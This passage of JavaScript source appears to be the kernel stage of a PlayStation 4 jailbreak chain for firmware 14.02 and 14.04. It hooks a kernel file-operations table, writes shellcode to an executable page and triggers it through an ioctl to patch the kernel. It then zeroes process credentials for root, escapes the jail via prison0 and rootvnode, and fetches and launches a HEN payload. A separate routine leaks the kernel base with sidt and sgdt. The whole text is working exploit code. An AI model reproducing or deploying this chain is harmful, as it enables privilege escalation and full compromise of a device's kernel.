  const locked = maps.dv.getUint32(hit * TUNE.stride + 0x88, true);
  const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08);
  const now = rights % 256, ceiling = Math.floor(rights / 256) % 256;

  say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16)
      + " ceiling=0x" + ceiling.toString(16));
  if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0
      || Math.floor(now / 4) % 2 !== 1) {
    say("    not the mapping we want -- nothing written"); return false;
  }

  let widened = rights;
  if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200;

  // --- [5-jit] jitshm_create(533) path (run24) ---
  // Breaks the 14.04 chicken-and-egg: mprotect(hostPage,RWX) needs BOOTSTRAP to have
  // already patched the kernel, but BOOTSTRAP needs a writable+executable page to live at.
  // jitshm gives an RWX page from userland without touching the kernel, so we write
  // BOOTSTRAP there and hook ftab[0x18] to it -- the ioctl dispatch then executes BOOTSTRAP
  // in ring0 without ever needing hostPage to be writable first.
  let _jva = null, _jfd_exploit = -1;
  if (is1404) { try {
    const _jname2 = cstr("jit0x");
    if (STATE.stubs && STATE.stubs[533]) {
      _jfd_exploit = host().callAddr(STATE.stubs[533], [_jname2.at, 0x10000, 0]).i32;
    }
    if (_jfd_exploit < 0) _jfd_exploit = sc(533, _jname2.at, 0x10000, 0).i32;
    if (_jfd_exploit < 0) _jfd_exploit = sc(533, 0, 0x10000, 0).i32;
    if (_jfd_exploit >= 0) {
      const _jmm2 = sc(S.mmap, 0, 0x10000, 7, 1, _jfd_exploit, 0);
      const _jlo2 = _jmm2.lo >>> 0;
      if (_jlo2 !== 0xffffffff && _jlo2 !== 0) {
        _jva = v(_jlo2, _jmm2.hi >>> 0);
        say("[5-jit] RWX page at 0x" + _jlo2.toString(16) + " fd=" + _jfd_exploit + " -- jitshm path ACTIVE");
      } else {
        say("[5-jit] mmap failed e=" + host().errno() + " -- using hostFree path");
        sc(S.close, _jfd_exploit); _jfd_exploit = -1;
      }
    } else {
      say("[5-jit] sc(533) fd=" + _jfd_exploit + " e=" + host().errno() + " -- using hostFree path");
    }
  } catch(e) { say("[5-jit] ex: " + e.message); } }

  const wRights = alloc(16); wRights.dv.setUint32(0, widened >>> 0, true);
  const wTable = alloc(16); pokeAt(wTable, 0, ftab.at);
  pokeAt(ftab, 0x18, _jva !== null ? _jva : hostFree);

  const r3 = shot.take(function (c) {
    c.put(plus(here, 0x5c), wRights.at, 4);
    c.put(plus(file, 0x08), wTable.at, 8);
  });
  say("[5] widen and hook: " + (r3 === null ? ("null -- " + shot.why) : r3));
  if (!ran(r3)) { say("    chain did not run -- kernel untouched"); STATE.retry = true; return false; }

  const boot = unhex(BOOTSTRAP);
  if (K.anchor === 0xe6c30) {
    for (let bi = 0; bi < boot.length - 6; bi++) {
      if (boot[bi] === 0xc6 && boot[bi+1] === 0x81 && boot[bi+3] === 0xaa
          && boot[bi+4] === 0x1f && boot[bi+5] === 0x00 && boot[bi+6] === 0x37) {
        boot[bi+3] = 0xae;
        say("[5b] bootstrap fixup: offset byte at +" + bi + " shifted aa->ae (+0x400)");
      }
    }
  }

  // [5c] jitshm path: write BOOTSTRAP to the already-RWX jitshm page.
  // If that fails (mmap returned a bad VA or write-verify fails), fall back to
  // hostFree and re-hook the ops table so the ioctl still lands correctly.
  if (_jva !== null) {
    wrbuf(_jva, boot);
    if (!sameBytes(rdbuf(_jva, boot.length), boot)) {
      say("[5c] jitshm write verify failed -- falling back to hostFree");
      pokeAt(ftab, 0x18, hostFree);
      const _r3b = shot.take(function(c) { c.put(plus(file, 0x08), wTable.at, 8); });
      say("[5c] fallback re-hook: " + (_r3b === null ? ("null -- " + shot.why) : _r3b));
      _jva = null;
    } else {
      say("[5c] BOOTSTRAP written to jitshm RWX page 0x" + (_jva.low >>> 0).toString(16));
    }
  }
  if (_jva === null) {
    if (sc(S.mprotect, hostPage, 0x1000, 7).i32 !== 0) {
      say("    page did not turn writable -- not calling into it"); return false;
    }
    wrbuf(hostFree, boot);
    if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
      say("    bootstrap did not stick"); return false;
    }
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };

  // Verify every patch site against the original bytes before writing.
  // On 14.04: offsets verified against kernel-14.04.bin (sha256:02a24fef).
  // On 14.02: offsets from clean-kernel dump. Either all 15 recognized, or no patch pass.
  let originalSites = 0, alreadySites = 0;
  for (let i = 0; i < PATCHES.length; i++) {
    const off = PATCHES[i][0];
    const next = unhex(PATCHES[i][1]);
    const orig = unhex(PATCHES[i][3]);
    const cur = k.read(kat(off), orig.length);
    if (cur && sameBytes(cur, orig)) { originalSites++; continue; }
    if (cur && sameBytes(cur, next)) { alreadySites++; continue; }
    say("[7b] BLOCKED " + PATCHES[i][2] + " at 0x" + off.toString(16)
        + " read=" + (cur ? Array.from(cur).map(x => x.toString(16).padStart(2, "0")).join("") : "unreadable")
        + " expected=" + PATCHES[i][3] + " or " + PATCHES[i][1]);
    return failOut("[7b] kernel signature mismatch (fw=" + (is1404 ? "14.04" : "14.02") + ") -- NO kernel patch pass run");
  }
  say("[7b] kernel patch preflight PASS (" + (is1404 ? "14.04-verified" : "14.02") + "): " + originalSites
      + " original, " + alreadySites + " already matching; no heuristic offsets used");

  if (!k.apply(kbase, PATCHES)) { return failOut("[8] the patch pass did not return"); }
  let done = 0, failed = null;
  for (let i = 0; i < PATCHES.length; i++) {
    const bytes = unhex(PATCHES[i][1]);
    const got = k.read(kat(PATCHES[i][0]), bytes.length);
    if (got && sameBytes(got, bytes)) done++; else failed = failed || PATCHES[i][2];
  }
  say("[8] " + done + " of " + PATCHES.length + " kernel patches in place"
      + (failed ? (" -- first missing: " + failed) : ""));
  if (done < PATCHES.length) { return failOut("     refusing to go on with a half patched kernel"); }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);
  k.write_v(plus(fdt, 0x18), rootvnode);

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },
    data_base: kbase,
  };

  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  // Firmware 14.02/14.04 port: do NOT apply the old unvalidated debug-menu
  // RCMgr kernel-code mutations. This feature is not required to initialize HEN.

  /* ---- EXERCISE ps4-hen RAW PAYLOAD, NO BINARY REWRITES ----
     run22: at sprays=48 (~66MB total), post-escape fetch is safe.
     14.04: loadPayload("hen1404.bin") -- fetches inline, no pre-fetch needed.
     14.02: loadPayload("hen1402_184.bin", preflightHen) -- vorab, no second fetch. */
  if (!is1404) {
    const payloadFile = "hen1402_184.bin";
    say("[p] Attempting ps4-hen raw payload (" + payloadFile + ") for fw 14.02");
    try {
      iface.payload = await loadPayload(payloadFile, preflightHen);
    } catch (e) {
      say("[p] Error starting HEN thread: " + (e && e.message));
      iface.payload = false;
    }
    if (!iface.payload) {
      say("[p] HEN thread failed to start; no success reported");
      return false;
    }
    say("[p] HEN thread created; waiting 4s then reading hook sites for verification");
    say("  Kernel patch readback: " + done + "/" + PATCHES.length + " (not semantic validation)");
    say("  THIS IS AN EXPERIMENTAL 14.02 TEST, NOT CONFIRMED SUCCESS");
    (function() {
      var _k = k, _kbase = kbase, _is1404 = is1404;
      setTimeout(function() {
        try {
          verifyHenHooks(_k, _kbase, _is1404);
        } catch (e) {
          say("[hen-beacon] verification threw: " + (e && e.message));
        }
      }, 4000);
    })();
  } else {
    say("[p] 14.04: loading hen1404.bin (sprays=48, ~66MB -- post-escape fetch safe)");
    try {
      iface.payload = await loadPayload("hen1404.bin");
    } catch (e) {
      say("[p] 14.04 HEN error: " + (e && e.message));
      iface.payload = false;
    }
    if (!iface.payload) {
      say("[p] 14.04 HEN thread did NOT start");
    } else {
      say("[p] 14.04 HEN thread started -- GoldHEN should be active");
      (function() {
        var _k = k, _kbase = kbase, _is1404 = is1404;
        setTimeout(function() {
          try { verifyHenHooks(_k, _kbase, _is1404); }
          catch (e) { say("[hen-beacon] threw: " + (e && e.message)); }
        }, 4000);
      })();
    }
  }

  return iface;
}

/* ------------------------------------------------------- Payload Loader */

async function fetchBytes(url, tag) {
  try {
    const r = await fetch(url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now());
    if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
    return new Uint8Array(await r.arrayBuffer());
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  }
}

async function loadPayload(url, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }

  if (!blob.length) { say("[p] " + url + " is empty"); return false; }
  // size guard only on the specific 14.02 build where reference size is known
  if (url === "hen1402_184.bin" && !_is1404 && blob.length !== 764096) {
    say("[p] hen1402_184.bin wrong length " + blob.length + " (expected 764096), stopping");
    return false;
  }
  if (blob[0] !== 0xe9) {
    say("[p] " + url + " does not start with a jmp -- not a raw payload, refusing");
    return false;
  }

  const size = (blob.length + 0x3fff) & ~0x3fff;
  const m = sc(S.mmap, 0, size, 3, 0x1002, -1, 0);
  const entry = v(m.lo, m.hi);
  if (m.i32 === -1 || (entry.hi >>> 0) === 0) {
    say("[p] mmap failed, errno " + c.errno()); return false;
  }
  
  for (let o = 0; o < size; o += 0x1000) wr4(plus(entry, o), 0);
  if (sc(S.mprotect, entry, size, 7).i32 !== 0) {
    say("[p] mprotect rwx failed, errno " + c.errno()); return false;
  }
  codeAt(entry, 0).hex("c3");
  const probe = c.callAddr(entry, []);
  if (probe === undefined || probe === null) {
    say("[p] entry page does not execute in ring 3 -- stopping"); return false;
  }
  say("[p] entry page executes in ring 3, loading payload");

  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    c.p.write8(plus(entry, o), v(lo >>> 0, hi >>> 0));
  }
  for (let o = 0; o < blob.length; o += 8) {
    let lo = 0, hi = 0;
    for (let k = 0; k < 4; k++) lo |= (blob[o + k] || 0) << (8 * k);
    for (let k = 0; k < 4; k++) hi |= (blob[o + 4 + k] || 0) << (8 * k);
    const q = c.p.read8(plus(entry, o));
    if ((q.low >>> 0) !== (lo >>> 0) || (q.hi >>> 0) !== (hi >>> 0)) {
      say("[p] copy mismatch at 0x" + o.toString(16)); return false;
    }
  }
  
  // This version does NOT rewrite the official HEN executable in memory.
  // 0x1068 / 0x1136 / 0x3490 are not safe, generic patch locations.
  say("[p] HEN payload (" + url + ") copied byte-for-byte; starting raw-payload thread");

  const SLOT_1352 = 0x3cb9c00;
  const slot = (c.off && c.off.wk___imp_pthread_create !== undefined)
    ? c.off.wk___imp_pthread_create : SLOT_1352;
  if (!c.webkitBase || !c.libkernelBase) {
    say("[p] no module bases -- payload sits loaded at " + text(entry) + ", not started");
    return false;
  }
  const fnr = c.p.read8(c.webkitBase.add32(slot));
  const fn = v(fnr.low, fnr.hi);
  const d = (fn.hi - (c.libkernelBase.hi >>> 0)) * LOW + (fn.low - (c.libkernelBase.low >>> 0));
  if ((fn.hi >>> 0) !== (c.libkernelBase.hi >>> 0) || d <= 0 || d > 0x400000) {
    say("[p] slot +0x" + slot.toString(16) + " holds " + text(fn)
        + ", not inside libkernel " + text(c.libkernelBase) + " -- not calling it");
    return false;
  }
  say("[p] pthread_create at " + text(fn) + " = libkernel +0x" + d.toString(16));

  const thr = alloc(8);
  thr.u8.fill(0);
  const rc = c.callAddr(fn, [thr.at, 0, entry, 0]).i32;
  const handle = qAt(thr, 0);
  const started = rc === 0 && (handle.hi >>> 0) > 0;
  say("[p] " + blob.length + " bytes at " + text(entry) + ", thread rc=" + rc
      + (started ? " -- running" : " -- did NOT start"));
  return started;
}

/* rwxtest — anonymous RWX mmap executability + sidt/sgdt kbase probe.
 * Runs AFTER the WebKit primitive is established. Steps:
 *   1. mmap(NULL,0x1000,7,0x1002,-1,0) — direct PROT_RWX anonymous page
 *   2. Write bare-ret (C3) → call → log "bare ret SURVIVED" (page is executable)
 *   3. Write sidt [rdi]; ret (0F 01 0F C3) → call → log idtr, derive kbase
 *   4. Write sgdt [rdi]; ret (0F 01 07 C3) → call → log gdt base, derive kbase
 * Log lines are synced to log-server via say() before each call.
 * When the process dies at a step, the last logged line marks the failure point. */
export function rwxtest(ctx) {
  STATE.ctx = ctx;
  const say = function(msg) { ctx.mark("rwx", msg); };

  const noStub = seedStubs();
  if (noStub.length) {
    say("missing stubs: " + noStub.join(",") + " -- cannot call mmap");
    return;
  }

  // mmap(NULL, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC=7, MAP_PRIVATE|MAP_ANON=0x1002, -1, 0)
  const mr = sc(S.mmap, 0, 0x1000, 7, 0x1002, -1, 0);
  const pg = v(mr.lo >>> 0, mr.hi >>> 0);
  say("mmap RWX rc=" + (mr.lo >>> 0) + " e=" + host().errno()
      + " addr=0x" + (mr.hi >>> 0).toString(16) + (mr.lo >>> 0).toString(16).padStart(8, "0"));
  if (mr.i32 === -1 || (mr.hi >>> 0) === 0) {
    say("mmap FAILED -- no exec page");
    return;
  }

  // Test 1: bare ret (C3) — proves the page is actually executable
  codeAt(pg, 0).hex("c3");
  say("calling bare ret");
  try {
    const r1 = ctx.callAddr(pg, []);
    say("bare ret SURVIVED -- page is executable (rax.lo=" + (r1 && r1.lo) + ")");
  } catch (e) {
    say("bare ret THREW: " + (e && e.message || String(e)));
    return;
  }

  // Test 2: sidt [rdi]; ret (0F 01 0F C3) — leaks IDTR.base → kbase = base - 0x21c1a00
  const idtBuf = alloc(16);
  idtBuf.u8.fill(0);
  codeAt(pg, 0).hex("0f010fc3");
  say("calling sidt");
  try {
    ctx.callAddr(pg, [idtBuf.at]);
    const idtBaseLo = idtBuf.dv.getUint32(2, true) >>> 0;
    const idtBaseHi = idtBuf.dv.getUint32(6, true) >>> 0;
    const idtLimit  = idtBuf.dv.getUint16(0, true);
    say("sidt SURVIVED idtr=0x" + idtBaseHi.toString(16) + idtBaseLo.toString(16).padStart(8, "0")
        + " limit=0x" + idtLimit.toString(16));
    const borrow = (idtBaseLo >>> 0) < 0x21c1a00 ? 1 : 0;
    const kbLo   = (idtBaseLo - 0x21c1a00) >>> 0;
    const kbHi   = (idtBaseHi - borrow) >>> 0;
    say("kbase=0x" + kbHi.toString(16) + kbLo.toString(16).padStart(8, "0") + "  (sidt: idtr-0x21c1a00)");
  } catch (e) {
    say("sidt THREW: " + (e && e.message || String(e)) + " -- falling to sgdt");
  }

  // Test 3: sgdt [rdi]; ret (0F 01 07 C3) — leaks GDTR.base → kbase = base - 0x21c0000
  const gdtBuf = alloc(16);
  gdtBuf.u8.fill(0);
  codeAt(pg, 0).hex("0f0107c3");
  say("calling sgdt");
  try {
    ctx.callAddr(pg, [gdtBuf.at]);
    const gdtBaseLo = gdtBuf.dv.getUint32(2, true) >>> 0;
    const gdtBaseHi = gdtBuf.dv.getUint32(6, true) >>> 0;
    const gdtLimit  = gdtBuf.dv.getUint16(0, true);
    say("sgdt SURVIVED gdt=0x" + gdtBaseHi.toString(16) + gdtBaseLo.toString(16).padStart(8, "0")
        + " limit=0x" + gdtLimit.toString(16));
    const borrow2 = (gdtBaseLo >>> 0) < 0x21c0000 ? 1 : 0;
    const kb2Lo   = (gdtBaseLo - 0x21c0000) >>> 0;
    const kb2Hi   = (gdtBaseHi - borrow2) >>> 0;
    say("kbase=0x" + kb2Hi.toString(16) + kb2Lo.toString(16).padStart(8, "0") + "  (sgdt: gdt-0x21c0000)");
  } catch (e) {
    say("sgdt THREW: " + (e && e.message || String(e)));
  }

  say("rwxtest done");
}

/* End of file */
export async function runAfterglow(ctx, opts) {
  const max = (opts && opts.tries) || 4;
  for (let n = 1; n <= max; n++) {
    const r = await attempt(ctx, opts);
    if (r) return r;
    if (!STATE.retry) return false;
    if (n === max) {
      say("gave up after " + n + " attempts");
      if (STATE.surfLines && STATE.surfLines.length) {
        say("[surf-recap]");
        for (var _si = 0; _si < STATE.surfLines.length; _si++) say(STATE.surfLines[_si]);
        try { document.title = "SURF: " + STATE.surfLines.join(" | "); } catch(e) {}
      }
      return false;
    }
    say("attempt " + n + " fell short -- going again");
    await new Promise(function (ok) { setTimeout(ok, 400); });
  }
  return false;
}
